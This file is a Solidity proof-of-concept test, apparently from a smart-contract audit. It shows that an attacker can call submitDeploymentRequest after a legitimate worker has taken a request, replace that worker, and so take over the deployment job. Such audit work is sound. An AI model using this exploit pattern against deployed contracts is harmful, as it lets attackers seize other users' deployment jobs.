// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid = keccak256("project-l11");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        address user = address(0xBEEF);
        vm.prank(user);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        // Legitimate worker picks up the issued request first.
        address worker = address(0x1234);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Attacker attempts to overwrite post-pickup.
        address attacker = address(0xA11CE);
        _attacker(attacker);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // If we reach here, the attacker overwrote the worker.
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker did not overwrite");
    }
}
